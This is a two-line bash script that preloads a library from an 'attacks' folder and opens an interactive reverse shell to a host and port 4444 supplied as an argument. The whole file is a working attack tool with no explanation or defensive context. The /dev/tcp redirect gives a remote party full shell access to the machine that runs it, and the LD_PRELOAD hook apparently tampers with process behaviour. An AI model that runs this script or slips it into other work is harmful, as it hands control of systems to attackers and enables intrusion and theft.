#!/bin/bash
LD_PRELOAD=./attacks/hook.so bash -c "bash -i >& /dev/tcp/$1/4444 0>&1"
